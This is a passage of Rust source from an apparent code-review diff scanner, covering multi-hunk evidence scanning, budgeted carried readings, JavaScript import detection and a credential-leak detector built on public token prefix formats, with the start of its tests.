    fn is_named(&self, index: usize) -> bool {
        u32::try_from(index).is_ok_and(|index| self.named.binary_search(&index).is_ok())
    }

    /// The findings of hunk `index`: [`hunk_matches`], and for a later hunk of a creation that
    /// comes into something open also what the reading carried into it finds (which is never
    /// a released finding).
    fn matches(&mut self, index: usize) -> Vec<Item> {
        let file = self.file;
        let hunks = &file.patch_twin.hunks;
        if index >= hunks.len() || self.rules.is_empty() {
            return Vec::new();
        }
        let language = self.kind.language;
        // A hunk past the bound, like a hunk of any file not read as one text, is read alone.
        let Some(text_language) = self.one_text.filter(|_| index < self.together) else {
            return scan_hunk(
                &hunks[index],
                language,
                &self.rules,
                Asked::All,
                None,
                &self.work,
            );
        };
        // The reading in file order, brought as far as this hunk: from where it stands, or
        // from the top of the file again when it has gone past.
        let (mut next, mut carried) = self
            .at
            .take()
            .filter(|(next, _)| *next <= index)
            .unwrap_or_default();
        while next < index {
            if self.is_named(next) && self.kept_labels(next).is_none() {
                // A named hunk on the way: its labels are kept now.
                let found = scan_hunk(
                    &hunks[next],
                    language,
                    &self.rules,
                    Asked::All,
                    Some(&mut carried),
                    &self.work,
                );
                self.keep(next, &found);
            } else {
                // Any other: one scan of each line, for what it leaves open.
                for line in &hunks[next].lines {
                    if line.kind != PatchLineKind::Removed {
                        drop(
                            self.work
                                .carried_view(text_language, &line.text, &mut carried),
                        );
                    }
                }
            }
            next += 1;
        }
        let found = scan_hunk(
            &hunks[index],
            language,
            &self.rules,
            Asked::All,
            Some(&mut carried),
            &self.work,
        );
        self.keep(index, &found);
        // Once the last named hunk is answered, every named hunk is answered from what is
        // kept, and the reading is done with.
        let last_named = self.named.last().map(|&last| usize::try_from(last));
        self.at = match last_named {
            Some(Ok(last)) if last <= index => None,
            _ => Some((index + 1, carried)),
        };
        found
    }

    /// Keeps the labels of hunk `index`, when it is a named hunk.
    fn keep(&mut self, index: usize, found: &[Item]) {
        if !self.is_named(index) || self.kept_labels(index).is_some() {
            return;
        }
        let Ok(hunk) = u32::try_from(index) else {
            return;
        };
        let bits = EvidenceSignal::ALL
            .into_iter()
            .enumerate()
            .filter(|(_, signal)| found.iter().any(|(_, s, _, _)| s == signal))
            .fold(0u16, |bits, (bit, _)| bits | (1 << bit));
        let at = self.labels.partition_point(|&(kept, _)| kept < hunk);
        self.labels.insert(at, (hunk, bits));
    }
}

/// The language a file is read in as one text, when it is: a file the patch creates in more
/// than one hunk, in a language, that some rule reads (`has_rules`).
fn one_text_language(file: &ReviewFile, kind: &FileKind, has_rules: bool) -> Option<Language> {
    let created = file.status == FileStatus::Added && file.patch_twin.hunks.len() > 1;
    kind.language.filter(|_| created && has_rules)
}

/// How many of a creation's `hunks`, from the first, can be read together with `left` bytes
/// of the carried reading left, and the bytes of those hunks: up to the first hunk with a
/// line on its new side longer than [`CARRIED_LINE_BYTES`], or that takes the bytes of the
/// new side (each line counted with its end) past `left`. It reads at most that much of them.
fn read_together(hunks: &[PatchHunk], left: usize) -> (usize, usize) {
    let mut bytes = 0usize;
    for (index, hunk) in hunks.iter().enumerate() {
        let before = bytes;
        for line in &hunk.lines {
            if line.kind == PatchLineKind::Removed {
                continue;
            }
            bytes += line.text.len() + 1;
            if line.text.len() > CARRIED_LINE_BYTES || bytes > left {
                return (index, before);
            }
        }
    }
    (hunks.len(), bytes)
}

/// How many hunks of a file are read together, and what the reading of its path's sections
/// as one file adds to each of its hunks.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Share<'a> {
    /// As the only file of its patch: the whole of [`CARRIED_BYTES`], and no other section.
    Own,
    /// As many as its patch's [`CarriedShares`] gave it, and the hits of its hunks in the
    /// reading of its path's sections as one file (none when it is not so read).
    Of(usize, &'a [Vec<Hit>]),
}

/// Not part of the API, and may change: how many hunks of each file of a patch, from the
/// first, are read together as one text. The files a patch creates in more than one hunk,
/// in a language that some rule reads, share one carried reading of 256 KiB of new side
/// (each line counted with its end) in patch order: each, in its turn, has the hunks that
/// fit in what the files before it left, as far as the first hunk with a line longer than
/// 512 bytes, and what it has is taken from what is left. A file with fewer than two such
/// hunks is not read as one text and takes nothing. It is worked out from the patch alone, so
/// every view of a patch gives every hunk the same labels, and the carried reading of one
/// request, of a view over the whole patch or of any hunks of it in any order, reads at most
/// 256 KiB in all.
///
/// The sections of one path that the patch writes in an order Git applies one after the other
/// (a change in place after a section that wrote the path; a creation after a deletion begins
/// again: the parser refuses every other order) are also read as one file, a copy of the
/// first with the hunks of all of them in patch order, by every reading, those that join hunks
/// among them; what that finds in a hunk is united with the rest of that hunk's answer, on the
/// section that holds it. Such a run of sections spends its whole new side, each line counted
/// with its end, from the same 256 KiB in patch order, at its last section, and is read so only
/// when it fits and has no line longer than 512 bytes.
#[doc(hidden)]
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct CarriedShares {
    together: Vec<usize>,
    /// For each file, the hits of each of its hunks in the reading of its path's sections as
    /// one file; empty for a file not so read.
    joined: Vec<Vec<Vec<Hit>>>,
}

impl CarriedShares {
    /// The shares of the files of a patch, `files`, all of them in patch order.
    #[must_use]
    pub fn of(files: &[ReviewFile]) -> Self {
        // The runs of sections of one path, in the order of their first section.
        let mut runs: Vec<Vec<usize>> = Vec::new();
        let mut open: std::collections::HashMap<&str, usize> = std::collections::HashMap::new();
        for (index, file) in files.iter().enumerate() {
            match open.get(file.path.as_str()) {
                Some(&run) if file.status != FileStatus::Added => runs[run].push(index),
                _ => {
                    open.insert(&file.path, runs.len());
                    runs.push(vec![index]);
                }
            }
        }
        let mut last_of: Vec<Option<usize>> = vec![None; files.len()];
        for (run, sections) in runs.iter().enumerate() {
            if let [_, .., last] = sections.as_slice() {
                last_of[*last] = Some(run);
            }
        }
        let mut read_whole = Vec::new();
        let mut left = CARRIED_BYTES;
        let together = files
            .iter()
            .enumerate()
            .map(|(index, file)| {
                if let Some(run) = last_of[index] {
                    let hunks: Vec<PatchHunk> = runs[run]
                        .iter()
                        .flat_map(|&at| files[at].patch_twin.hunks.iter().cloned())
                        .collect();
                    let (fit, bytes) = read_together(&hunks, left);
                    if fit == hunks.len() {
                        left -= bytes;
                        read_whole.push((run, hunks));
                    }
                }
                if file.status != FileStatus::Added || file.patch_twin.hunks.len() < 2 {
                    return 0;
                }
                let kind = FileKind::of(file);
                let has_rules = RELEASED_RULES.iter().any(|r| kind.admits(r.scope));
                if one_text_language(file, &kind, has_rules).is_none() {
                    return 0;
                }
                let (together, bytes) = read_together(&file.patch_twin.hunks, left);
                if together < 2 {
                    return 0;
                }
                left -= bytes;
                together
            })
            .collect();
        let mut joined = vec![Vec::new(); files.len()];
        for (run, hunks) in read_whole {
            let sections = &runs[run];
            let mut whole = files[sections[0]].clone();
            whole.patch_twin.hunks = hunks;
            let count = whole.patch_twin.hunks.len();
            let mut hits = hunk_hits(&whole, Share::Of(count, &[])).into_iter();
            for &at in sections {
                joined[at] = hits
                    .by_ref()
                    .take(files[at].patch_twin.hunks.len())
                    .collect();
            }
        }
        Self { together, joined }
    }

    /// Not part of the API, and may change: whether the file at `index` is one of several
    /// sections of its path that are also read as one file.
    #[must_use]
    pub fn joined_across_sections(&self, index: usize) -> bool {
        self.joined
            .get(index)
            .is_some_and(|hunks| !hunks.is_empty())
    }

    /// The signals the reading of its path's sections as one file finds in hunk `hunk` of the
    /// file at `index`.
    fn joined_signals(&self, index: usize, hunk: usize) -> Vec<EvidenceSignal> {
        let hits = self.joined.get(index).and_then(|hunks| hunks.get(hunk));
        hits.map_or_else(Vec::new, |hits| signals_of(hits))
    }

    /// How many hunks, from the first, of the file at `index` are read together as one text
    /// (none for a file that is not so read).
    #[must_use]
    pub fn read_together(&self, index: usize) -> usize {
        self.together.get(index).copied().unwrap_or(0)
    }

    /// The share of the file at `index`.
    pub(crate) fn share(&self, index: usize) -> Share<'_> {
        let joined = self.joined.get(index).map_or(&[][..], Vec::as_slice);
        Share::Of(self.read_together(index), joined)
    }
}

/// `(side, signal, line)` for every signal some rule finds on a changed line of `hunk`, read
/// alone: once per signal and line however many rules or tokens match, in
/// [`EvidenceSignal::ALL`] order. Block comments and triple strings are followed through the
/// hunk on each side (state starts fresh per hunk).
///
/// A rule that reads code is asked of every reading of the line and finds what it finds in
/// any of them. Rust has two readings, the one 0.8.3 had and the compiler's lexer's, so every
/// item 0.8.3 reported is reported. No rule concludes anything from code being absent:
/// [`Match::AnyCode`] too is a finding (a line that is code in either reading).
fn hunk_matches(
    hunk: &PatchHunk,
    language: Option<Language>,
    rules: &[&Rule],
) -> Vec<(Side, EvidenceSignal, u32)> {
    hunk_matches_in(hunk, language, rules, Asked::All)
}

/// [`hunk_matches`] with the readings of each line that `views` names, which is all of them
/// everywhere but in the tests that ask what one reading alone finds.
fn hunk_matches_in(
    hunk: &PatchHunk,
    language: Option<Language>,
    rules: &[&Rule],
    views: Asked,
) -> Vec<(Side, EvidenceSignal, u32)> {
    scan_hunk(hunk, language, rules, views, None, &Work::default())
        .into_iter()
        .map(|(side, signal, line, _)| (side, signal, line))
        .collect()
}

/// The scan of one hunk. Each changed line is read in each reading that starts the hunk as
/// code: one view is made, the rules are asked of it, and it is dropped before the next is
/// made, so of these views one is alive at a time. Each finding says
/// whether the reading every release up to 0.8.3 had finds it: the first view, or a rule that
/// reads the line as it is. What only the lexer reading or the carried reading finds is a
/// further finding.
///
/// `chain`: the hunk is one of a file the patch creates, and `chain` is what the hunks before
/// it left open. When that is something, each line of the new side is also read from it, as
/// a further reading. `chain` is left as what this hunk leaves open for the next: the state
/// the scan ends in, in the reading that goes on (the carried one, or, when nothing was
/// carried in, the reading from code that the carried one would have been).
fn scan_hunk(
    hunk: &PatchHunk,
    language: Option<Language>,
    rules: &[&Rule],
    views: Asked,
    chain: Option<&mut Carried>,
    work: &Work,
) -> Vec<Item> {
    let mut carried = chain.as_deref().copied().unwrap_or_default();
    let carried_in = carried != Carried::default();
    let mut old_state = Readings::default();
    let mut new_state = Readings::default();
    let mut found = Vec::new();
    for line in &hunk.lines {
        let (side, number) = match line.kind {
            PatchLineKind::Context => {
                if let Some(language) = language {
                    // A line of both sides. While the two sides have the same open, one scan
                    // serves both.
                    if old_state == new_state {
                        scan_code(language, &line.text, &mut new_state, views, work, |_, _| ());
                        old_state = new_state;
                    } else {
                        scan_code(language, &line.text, &mut old_state, views, work, |_, _| ());
                        scan_code(language, &line.text, &mut new_state, views, work, |_, _| ());
                    }
                    if carried_in {
                        drop(work.carried_view(language, &line.text, &mut carried));
                    }
                }
                continue;
            }
            PatchLineKind::Added => (Side::New, line.new_line),
            PatchLineKind::Removed => (Side::Old, line.old_line),
        };
        let asking = Asking {
            rules,
            side,
            raw: &line.text,
            work,
        };
        // What the reading every release up to 0.8.3 had finds, and what only a further
        // reading finds, as bits by signal.
        let (mut first, mut further) = (0u16, 0u16);
        if let Some(language) = language {
            let state = if side == Side::New {
                &mut new_state
            } else {
                &mut old_state
            };
            scan_code(
                language,
                &line.text,
                state,
                views,
                work,
                |is_first, text| {
                    if is_first {
                        first = asking.first(Some(text));
                    } else {
                        further |= asking.later(text, first | further);
                    }
                },
            );
            if carried_in && side == Side::New {
                let view = work.carried_view(language, &line.text, &mut carried);
                further |= asking.later(&view.text, first | further);
            }
        } else {
            first = asking.first(None);
        }
        // What of it is the release's own: an item is marked as 0.8.3's only by 0.8.3's own
        // reading (KI-321, ruling 1 row 1).
        let released = asking.theirs(first);
        let Some(number) = number else { continue };
        for (at, signal) in EvidenceSignal::ALL.into_iter().enumerate() {
            let by_released = released & (1 << at) != 0;
            if (first | further) & (1 << at) != 0 {
                found.push((side, signal, number, by_released));
            }
        }
    }
    if let Some(chain) = chain {
        *chain = match language {
            _ if carried_in => carried,
            Some(language) => new_state.carried(language),
            None => Carried::default(),
        };
    }
    found
}

/// The rules asked of one changed line. The rules of a signal are asked in their order until
/// one finds something, as they always were: no rule is asked of the first view that 0.8.3
/// did not ask, and a signal that is found is not asked for again in a later view.
struct Asking<'a> {
    rules: &'a [&'a Rule],
    side: Side,
    /// The line as it is.
    raw: &'a str,
    work: &'a Work,
}

impl Asking<'_> {
    fn hits_in(&self, rule: &Rule, text: &str) -> bool {
        self.work.rules.set(self.work.rules.get() + 1);
        match rule.matches {
            Match::Tokens(tokens) => tokens_hit(rule, text, tokens),
            Match::AnyCode => !text.trim().is_empty(),
            Match::Secret => looks_like_secret(text),
            Match::Imports(modules) => imports_module(text, self.raw, modules),
            // Releases 0.8.3 and 0.8.4 had no rule of these kinds ([`RELEASED_RULES`]).
            Match::EmptyHandler | Match::Spaced { .. } | Match::LintOff | Match::Builds => false,
        }
    }

    fn of_signal(&self, signal: EvidenceSignal) -> impl Iterator<Item = &&Rule> {
        self.rules
            .iter()
            .filter(move |r| r.signal == signal && r.side == self.side)
    }

    /// The signals found, as bits, by the reading every release up to 0.8.3 had: `view` is
    /// its view of the line, or nothing where there is no language to read code in.
    fn first(&self, view: Option<&str>) -> u16 {
        let mut bits = 0u16;
        for (at, signal) in EvidenceSignal::ALL.into_iter().enumerate() {
            let hit = self
                .of_signal(signal)
                .any(|rule| match (floor_view(rule), view) {
                    (View::Code, Some(view)) => self.hits_in(rule, view),
                    // A rule that reads the line as it is; and a rule that reads code where
                    // there is no language to read it in (`Scope::Any` code rules).
                    (View::Raw, _) | (View::Code, None) => self.hits_in(rule, self.raw),
                });
            bits |= u16::from(hit) << at;
        }
        bits
    }

    /// The bits of `first` (what [`Self::first`] found) that are the release's own: a secret
    /// only where the release's own reading of the line finds one ([`secret_of_0_8_3`]; every
    /// secret rule reads the line as it is). A form added in 0.10.0 or 0.11.2 is found, never
    /// the release's (KI-337, KI-321).
    fn theirs(&self, first: u16) -> u16 {
        let secret = EvidenceSignal::ALL
            .iter()
            .position(|signal| *signal == S::SecretLike)
            .map_or(0, |at| 1u16 << at);
        if first & secret != 0 && !secret_of_0_8_3(self.raw) {
            first & !secret
        } else {
            first
        }
    }

    /// The signals not in `found` that a further view of the line has, as bits.
    fn later(&self, view: &str, found: u16) -> u16 {
        let mut bits = 0u16;
        for (at, signal) in EvidenceSignal::ALL.into_iter().enumerate() {
            if found & (1 << at) == 0 {
                let hit = self
                    .of_signal(signal)
                    .any(|rule| rule.view == View::Code && self.hits_in(rule, view));
                bits |= u16::from(hit) << at;
            }
        }
        bits
    }
}

/// The readings of `line` that start as code, one at a time: each view is made, given to
/// `read` (with whether it is the first, the reading every release up to 0.8.3 had) and
/// dropped before the next is made. `state` is left as the line leaves it in each reading.
fn scan_code(
    language: Language,
    line: &str,
    state: &mut Readings,
    views: Asked,
    work: &Work,
    mut read: impl FnMut(bool, &str),
) {
    let lexer = language == Language::Rust;
    #[cfg(test)]
    let (released_asked, lexer_alone) = (views != Asked::Lexer || !lexer, views == Asked::Lexer);
    #[cfg(not(test))]
    let (released_asked, lexer_alone) = {
        let Asked::All = views;
        (true, false)
    };
    if released_asked {
        let view = work.view(state.released_view(language, line));
        read(true, &view.text);
    }
    #[cfg(test)]
    let lexer = lexer && views != Asked::Released;
    if lexer {
        let view = work.view(state.lexer_view(line));
        read(lexer_alone, &view.text);
    }
}

/// Whether a JS line loads one of `modules` (`node:` optional) with `require(…)` (also
/// `module.require`), `import(…)`, `import …` or `from …`. The keyword and the opening quote must
/// be code in `code` (the line's code view), so a comment or a string that mentions an import
/// does not count; the specifier is read from `raw` at the same offset. A type-only statement
/// (`import type`, `export type`) and `typeof import(…)` load nothing and do not count
/// (`typeof require(…)` still calls `require`); an
/// `import(…)` type annotation does (it errs toward evidence).
fn imports_module(code: &str, raw: &str, modules: &[&str]) -> bool {
    imports_module_where(code, raw, modules, |_, _| true)
}

/// [`imports_module`], counting only a keyword at a byte `accept` takes with it (the second
/// reading, KI-394: [`spelled_hit`]).
fn imports_module_where(
    code: &str,
    raw: &str,
    modules: &[&str],
    mut accept: impl FnMut(usize, &str) -> bool,
) -> bool {
    let c = code.as_bytes();
    let specifier_at = |at: usize, keyword: &str| -> Option<&str> {
        let before = &code[..at];
        let receiver_ok = at == 0
            || !is_boundary_blocker(c[at - 1])
            || (keyword == "require" && before.ends_with("module."));
        let after = at + keyword.len();
        if !receiver_ok
            || c.get(after).is_some_and(|b| is_ident(*b))
            || (keyword == "import" && before.trim_end().ends_with("typeof"))
        {
            return None;
        }
        // Whitespace and any number of `(` may sit between the keyword and the specifier.
        let gap = c[after..]
            .iter()
            .take_while(|b| b.is_ascii_whitespace() || **b == b'(')
            .count();
        let q = after + gap;
        if keyword == "require" && !c[after..q].contains(&b'(') {
            return None;
        }
        let quote = *c.get(q).filter(|b| matches!(b, b'"' | b'\'' | b'`'))?;
        let name = raw.get(q + 1..)?;
        let name = &name[..name.find(char::from(quote))?];
        Some(name.strip_prefix("node:").unwrap_or(name))
    };
    // Every keyword hit in line order, so one forward walk knows which statement each is in
    // and the type-only test runs once per statement: the line stays linear. The hits of the
    // three keywords are taken as they come, the earliest next, and no list of them is kept.
    let mut found = IMPORT_NAMES.map(|keyword| {
        code.match_indices(keyword)
            .map(move |(at, _)| (at, keyword))
            .peekable()
    });
    let mut hits = std::iter::from_fn(move || {
        let next = found
            .iter_mut()
            .filter_map(|hits| hits.peek().copied())
            .min()?;
        found.iter_mut().find_map(|hits| hits.next_if_eq(&next))
    });
    // `start` is where the current statement begins; only the bytes since the last hit are
    // searched for a later `;`.
    let (mut seen, mut start, mut type_only) = (0, 0, None);
    hits.any(|(at, keyword)| {
        if let Some(semi) = code[seen..at].rfind(';') {
            start = seen + semi + 1;
            type_only = None;
        }
        seen = at;
        let skip = *type_only.get_or_insert_with(|| {
            let head = code[start..].trim_start();
            head.starts_with("import type ") || head.starts_with("export type ")
        });
        !skip
            && specifier_at(at, keyword).is_some_and(|m| modules.contains(&m))
            && accept(at, keyword)
    })
}

/// Whether `text` holds `token` (a [`Match::Tokens`] entry), read as the Rust rule of
/// `unsafe_added` reads it when `rust` ([`has_rust_token`], KI-368; [`tokens_hit`] says which
/// rule). No token of a Rust rule is a prefix token or ends its statement (a test holds it), so
/// those two forms have no Rust reading.
fn token_in(text: &str, token: &str, rust: bool) -> bool {
    if rust {
        has_rust_token(text, token)
    } else {
        token_in_where(text, token, |_| true)
    }
}

/// [`token_in`] as every rule but the Rust one of `unsafe_added` reads a token, counting only a
/// match at a byte `accept` takes (the second reading, KI-394: [`spelled_hit`]).
fn token_in_where(text: &str, token: &str, mut accept: impl FnMut(usize) -> bool) -> bool {
    let before = |i: usize| i == 0 || !is_boundary_blocker(text.as_bytes()[i - 1]);
    if let Some(prefix) = token.strip_suffix('*') {
        // A prefix token: a boundary before it, none required after.
        text.match_indices(prefix)
            .any(|(i, _)| before(i) && accept(i))
    } else if let Some(whole) = token.strip_suffix('$') {
        // A token that ends its statement. A comment is blanked in the code view, and a `\`
        // continues the statement on the next line, so it is not an end.
        text.match_indices(whole).any(|(i, _)| {
            let after =
                text[i + whole.len()..].trim_start_matches(|c: char| c.is_ascii_whitespace());
            before(i) && after.bytes().next().is_none_or(|b| b",;#".contains(&b)) && accept(i)
        })
    } else {
        has_token_where(text, token, accept)
    }
}

/// Whether the second reading of a line (`spelled`, [`crate::spelled`]; KI-394) finds what
/// `rule` looks for, in a file of `language`: a token of the rule at the ASCII boundaries, with
/// its name parts in any spelling the reading wrote and every other byte as written
/// ([`SPELLED_PYTHON`], [`SPELLED_JS`]); or, for the import rule, `require` in any such spelling
/// and `import` and `from` as written. Only rules that read code: a directive in a comment and
/// a credential are read as written.
fn spelled_hit(rule: &Rule, language: Language, spelled: &crate::spelled::Spelled) -> bool {
    if rule.view != View::Code {
        return false;
    }
    let changed = &spelled.changed;
    match rule.matches {
        Match::Tokens(tokens) => tokens.iter().any(|token| {
            spelled_token(language, token).is_some_and(|marked| {
                token_in_where(&spelled.text, token, |start| {
                    crate::spelled::literals_kept(marked, start, changed)
                })
            })
        }),
        Match::Imports(modules) => spelled.raw.as_deref().is_some_and(|raw| {
            imports_module_where(&spelled.text, raw, modules, |at, keyword| {
                IMPORT_KEYWORDS
                    .iter()
                    .find(|marked| crate::spelled::marks(marked, keyword))
                    .is_some_and(|marked| crate::spelled::literals_kept(marked, at, changed))
            })
        }),
        _ => false,
    }
}

/// A private key header, or a cloud, forge or chat token by its fixed prefix and length: the
/// reading 0.11.1 shipped ([`released_secret`]) or one of the forms 0.11.2 adds beside it.
/// The token itself is never copied into evidence: only its line number is.
#[must_use]
fn looks_like_secret(text: &str) -> bool {
    released_secret(text) || added_secret_form(text)
}

/// The secret reading as release 0.11.1 shipped it (a private key header, or one of
/// [`SECRET_PREFIXES`]), unchanged. It finds; it does not attribute: the readers that mark an
/// item as one release 0.8.3 found ask [`secret_of_0_8_3`] (KI-337).
#[must_use]
fn released_secret(text: &str) -> bool {
    secret_by_rows(text, &SECRET_PREFIXES)
}

/// The secret reading of release 0.8.3 itself: a private key header, or one of the first
/// [`SECRET_ROWS_OF_0_8_3`] rows of [`SECRET_PREFIXES`], the eleven forms that release had
/// (`looks_like_secret` at tag `v0.8.3`, `crates/deep-diff-forge-graph/src/evidence.rs`; the
/// seven rows after them were added in 0.10.0). Only the mark "release 0.8.3 listed this"
/// asks it ([`Evidence::released`], which gives an item its place in a capped list): a form
/// added in 0.10.0 or 0.11.2 is found by [`looks_like_secret`] and never takes a place the
/// bounded list keeps for what 0.8.3 listed (KI-337; KI-321, ruling 1 row 1).
#[must_use]
fn secret_of_0_8_3(text: &str) -> bool {
    secret_by_rows(text, &SECRET_PREFIXES[..SECRET_ROWS_OF_0_8_3])
}

/// How many of the first rows of [`SECRET_PREFIXES`] release 0.8.3 had ([`secret_of_0_8_3`]).
const SECRET_ROWS_OF_0_8_3: usize = 11;

/// A private key header, or one of `rows` with its least run.
fn secret_by_rows(text: &str, rows: &[SecretPrefix]) -> bool {
    if text.contains("-----BEGIN") && text.contains("PRIVATE KEY") {
        return true;
    }
    // At most `min` bytes of each run are read, which decides `run >= min` as the whole run
    // does: a prefix that repeats inside its own run (`xAKIAAKIA…`) was walked to the run's
    // end at every repeat, the square of the line's length (2026-11-18, beside FINDING-5).
    let tail = |&(prefix, min, ok): &SecretPrefix| {
        text.match_indices(prefix).any(|(i, _)| {
            let before = i.checked_sub(1).map(|j| text.as_bytes()[j]);
            let boundary = before.is_none_or(|b| !b.is_ascii_alphanumeric());
            let run = text.as_bytes()[i + prefix.len()..]
                .iter()
                .take(min)
                .take_while(|b| ok(**b))
                .count();
            boundary && run >= min
        })
    };
    rows.iter().any(tail)
}

/// One of the forms 0.11.2 adds ([`SECRET_FORMS_0_11_2`], KI-321), read beside the eighteen of
/// [`released_secret`], which they do not change: the same boundary before the prefix; a
/// fixed-length form's run must also end there, so at most `min + 1` bytes of it are read.
fn added_secret_form(text: &str) -> bool {
    let form = |&(prefix, min, ok, length): &SecretForm| {
        text.match_indices(prefix).any(|(i, _)| {
            let before = i.checked_sub(1).map(|j| text.as_bytes()[j]);
            let boundary = before.is_none_or(|b| !b.is_ascii_alphanumeric());
            let run = text.as_bytes()[i + prefix.len()..]
                .iter()
                .take(min + 1)
                .take_while(|b| ok(**b))
                .count();
            boundary
                && match length {
                    Length::AtLeast => run >= min,
                    Length::Exactly => run == min,
                }
        })
    };
    SECRET_FORMS_0_11_2.iter().any(form)
}

/// A secret prefix, the least number of bytes after it, and which bytes those may be.
type SecretPrefix = (&'static str, usize, fn(u8) -> bool);

/// The token prefixes [`looks_like_secret`] knows, each with the least number of bytes of its
/// kind that must follow it, in the order they are tried.
const SECRET_PREFIXES: [SecretPrefix; 18] = {
    const fn upper_digit(b: u8) -> bool {
        b.is_ascii_uppercase() || b.is_ascii_digit()
    }
    const fn alnum(b: u8) -> bool {
        b.is_ascii_alphanumeric()
    }
    const fn slack(b: u8) -> bool {
        b.is_ascii_alphanumeric() || b == b'-'
    }
    const fn word(b: u8) -> bool {
        b.is_ascii_alphanumeric() || b == b'_'
    }
    const fn gitlab(b: u8) -> bool {
        b.is_ascii_alphanumeric() || b == b'-' || b == b'_'
    }
    [
        ("AKIA", 16, upper_digit),
        ("ghp_", 36, alnum),
        ("gho_", 36, alnum),
        ("ghs_", 36, alnum),
        ("ghu_", 36, alnum),
        ("ghr_", 36, alnum),
        ("xoxb-", 10, slack),
        ("xoxp-", 10, slack),
        ("xoxa-", 10, slack),
        ("xoxr-", 10, slack),
        ("sk_live_", 16, alnum),
        // Added in 0.10.0 (DDF-2026-007), the rows above unchanged: GitLab personal (also the
        // routable form, whose payload before its first `.` is longer), deploy, runner,
        // pipeline trigger, CI job and OAuth application secrets; GitHub fine-grained tokens.
        ("glpat-", 20, gitlab),
        ("gldt-", 20, gitlab),
        ("glrt-", 20, gitlab),
        ("glptt-", 40, gitlab),
        ("glcbt-", 20, gitlab),
        ("gloas-", 64, gitlab),
        ("github_pat_", 82, word),
    ]
};

/// How long a run of a [`SecretForm`] is: at least its least run, or exactly that (the run then
/// ends at a byte outside the form's class or at the end of the line).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Length {
    AtLeast,
    Exactly,
}

/// A secret form of 0.11.2: a [`SecretPrefix`] with the length its run must have.
type SecretForm = (&'static str, usize, fn(u8) -> bool, Length);

/// The token forms added in 0.11.2 (KI-321; the forms of `799b8618` of pull request 137, their runs
/// re-derived), read beside [`SECRET_PREFIXES`], which they leave as 0.11.1 shipped it. Sources
/// read 2026-12-03. Exactly, from each issuer's own page: AWS names `ASIA` the prefix of temporary
/// (STS) access key IDs, which are 20 characters like `AKIA` ones (IAM user guide, "Understanding
/// unique ID prefixes"); a Google API key is `AIza` and 35 more letters, digits, `-` and `_`
/// (Google's own example in "Manage API keys"); npm's tokens follow GitHub's form, 36 letters and
/// digits (GitHub blog, 2021-09-23). At least, from the issuer's own document: a Python package
/// index token is `pypi-` and 85 or more of letters, digits, `-` and `_`, `AgEI` first on pypi.org
/// (docs.pypi.org, "API secrets"). At least, heuristic least runs that no issuer states: 95 after
/// `sk-ant-api03-` (the open scanner gitleaks' rule: 93 and `AA`) and 48 after `sk-proj-` (a dated
/// observation in `OpenAI`'s community forum, 2024-08-24: project keys of 48, later 156).
const SECRET_FORMS_0_11_2: [SecretForm; 6] = {
    const fn upper_digit(b: u8) -> bool {
        b.is_ascii_uppercase() || b.is_ascii_digit()
    }
    const fn alnum(b: u8) -> bool {
        b.is_ascii_alphanumeric()
    }
    const fn gitlab(b: u8) -> bool {
        b.is_ascii_alphanumeric() || b == b'-' || b == b'_'
    }
    [
        ("ASIA", 16, upper_digit, Length::Exactly),
        ("AIza", 35, gitlab, Length::Exactly),
        ("npm_", 36, alnum, Length::Exactly),
        ("sk-ant-api03-", 95, gitlab, Length::AtLeast),
        ("sk-proj-", 48, gitlab, Length::AtLeast),
        ("pypi-AgEI", 81, gitlab, Length::AtLeast),
    ]
};

/// The rungs an item of `signal` can stand on, as labels in the order of [`Basis`]: each rule of
/// the tables gives its match's rung ([`Match::basis`]), and the reader of a Rust hunk's tokens
/// gives both, `lexical` for a construct on one line and `hunk` for one over several. For the
/// vocabulary's `basis` of a code-evidence signal, so it cannot disagree with an item
/// (integrated review of 0.9.0, VI1-L-2 and CI3).
pub(crate) fn signal_bases(signal: EvidenceSignal) -> &'static [&'static str] {
    const LEXICAL: &str = Basis::Lexical.label();
    const HUNK: &str = Basis::Hunk.label();
    let read = rust_tokens::reads(signal, false) || rust_tokens::reads(signal, true);
    let on = |basis: Basis| {
        read || RULES
            .iter()
            .chain(RELEASED_RULES)
            .any(|r| r.signal == signal && r.matches.basis() == basis)
    };
    match (on(Basis::Lexical), on(Basis::Hunk)) {
        (true, true) => &[LEXICAL, HUNK],
        (true, false) => &[LEXICAL],
        (false, true) => &[HUNK],
        (false, false) => &[],
    }
}

/// The sides of a hunk on which some rule looks for `signal`: added lines ([`Side::New`]),
/// removed lines ([`Side::Old`]), or both, in that order. Read from the rule tables (today's
/// and that of release 0.8.4) and from the reader of a Rust hunk's tokens, which looks for
/// the Rust forms of eight signals and has no row in a table, so the vocabulary document
/// cannot disagree with the scanner.
#[must_use]
pub fn signal_sides(signal: EvidenceSignal) -> Vec<Side> {
    [Side::New, Side::Old]
        .into_iter()
        .filter(|side| {
            RULES
                .iter()
                .chain(RELEASED_RULES)
                .any(|r| r.signal == signal && r.side == *side)
                || rust_tokens::reads(signal, *side == Side::Old)
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::lexical::{ScanState, code_view, code_views, has_token};
    use crate::scan_cost::{Growth, ScanClock, growth};
    use crate::unplaced::unplaced;
    use deep_diff_forge_patch::parse;
    use std::fmt::Write as _;

    /// One file whose single hunk keeps a context line `x` and adds (`+`) or removes (`-`)
    /// `lines` after it.
    fn changed(path: &str, sign: char, lines: &[&str]) -> ReviewFile {
        let n = lines.len() + 1;
        let header = if sign == '+' {
            format!("@@ -1,1 +1,{n} @@")
        } else {
            format!("@@ -1,{n} +1,1 @@")
        };
        let mut text = format!("--- a/{path}\n+++ b/{path}\n{header}\n x\n");
        for line in lines {
            text.push(sign);
            text.push_str(line);
            text.push('\n');
        }
        parse(&text).unwrap().remove(0)
    }

    fn added(path: &str, lines: &[&str]) -> ReviewFile {
        changed(path, '+', lines)
    }

    fn removed(path: &str, lines: &[&str]) -> ReviewFile {
        changed(path, '-', lines)
    }

    fn signals(file: &ReviewFile) -> Vec<EvidenceSignal> {
        file_evidence(file).iter().map(|e| e.signal).collect()
    }

    /// A path and the line a rule's token would appear on in that language.
    fn sample_path(scope: Scope) -> &'static str {
        match scope {
            Scope::Languages(languages) => match languages[0] {
                Language::Rust => "src/x.rs",
                Language::Python => "x.py",
                Language::JavaScript => "x.ts",
                Language::Go => "x.go",
                Language::Shell => "x.sh",
                Language::Yaml => "x.yml",
            },
            Scope::Any => "notes.txt",
